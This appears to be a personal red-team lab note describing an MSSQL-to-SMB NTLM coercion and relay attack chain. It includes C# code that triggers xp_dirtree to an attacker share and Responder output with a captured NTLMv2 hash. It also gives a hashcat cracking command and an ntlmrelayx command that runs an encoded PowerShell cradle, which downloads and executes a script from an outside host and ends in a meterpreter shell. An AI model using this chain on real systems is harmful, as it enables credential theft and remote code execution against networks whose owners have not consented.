# Attack

## C\#

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLUNC
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try 
            {   
                con.Open();
                Console.WriteLine("Auth success!");
            }   
            catch
            {   
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   
            String query = "EXEC master..xp_dirtree \"\\\\192.168.0.70\\\\test\";";
            SqlCommand command = new SqlCommand(query, con);
            SqlDataReader reader = command.ExecuteReader();
            reader.Close();

            con.Close();
        }   
    }   
}
```

## On Kali

On Kali, use responder to simulate one SMB share and capture the Net-NTLM

```bash
┌──(root㉿kali)-[/home/jieliau]
└─# responder -I eth0 -wv 
[SMB] NTLMv2-SSP Client   : 192.168.0.20
[SMB] NTLMv2-SSP Username : xdrlab\MSSQLSRV$
[SMB] NTLMv2-SSP Hash     : MSSQLSRV$::xdrlab:e74edfaa9828a9fc:DEB30AFBFA7E5B7079C618BC716B9272:0101000000000000807B51309BFBDA01C494C9DFB71F18C40001000102001800440056004F00500001001E00570049004E002D005900550045005900410037004100510037003400470004003400570049004E002D00590055004500590041003700410051003700340047002E00440056004F0050002E004C004F00430041004C0003001400440056004F0050002E004C004F00430041004C0005001400440056004F0050002E004C004F00430041004C0007000800807B51309BFBDA0106000400020000000800300030000000000000000000000000300000A3A2839B99DCFEAEE963D1DE5B450D74571677C51307181B2F5A83AAE59BDFB90A001000000000000000000000000000000000000900220063006900660073002F003100390032002E003100360038002E0030002E00370030000000000000000000
```

## Crack the Hash

```bash
┌──(jieliau㉿kali)-[~]
└─$ hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

## Relay Attack

* Net-NTLM hash cannot be used in the PTH attack
* Only applicable on SMB signing is disabled

The attack scenario is the SQL service account is used on both SQLsrv and appsrv, we execute the C# code to force SQL server to authenticate back to Kali machine. We capture the Net-NTLM and relay to appsrv to execute the code which is reverse shell back to our Kali

```bash
# On Klai, we need to install impacket and powershell
# The first step is to translate the PS code to base64
jieliau@kali:~$ pwsh
PS /home/jieliau> $text = "(New-Object System.Net.WebClient).DownloadString('http://192.168.0.74/run.txt') | IEX"
PS /home/jieliau> $bytes = [System.Text.Encoding]::Unicode.GetBytes($text)
PS /home/jieliau> $EncodedText = [Convert]::ToBase64String($bytes)
PS /home/jieliau> $EncodedText
KABOAGUAdwAtAE8AY...


# We use impacket ntlmrelay to relay our attack to appsrv, which is 192.168.0.6
kali@kali:~$ sudo impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.0.6 -c 'powershell -enc KABOAGUAdwAtAE8A...'


# And on Kali, we will get metasploit reverse shell
[*] SMBD-Thread-3: Connection from XDRLAB/MSSQLSVC@192.168.0.5 controlled, attacking target smb://192.168.120.6
[*] Authenticating against smb://192.168.0.6 as XDRLAB/MSSQLSVC SUCCEED
meterpreter >
```
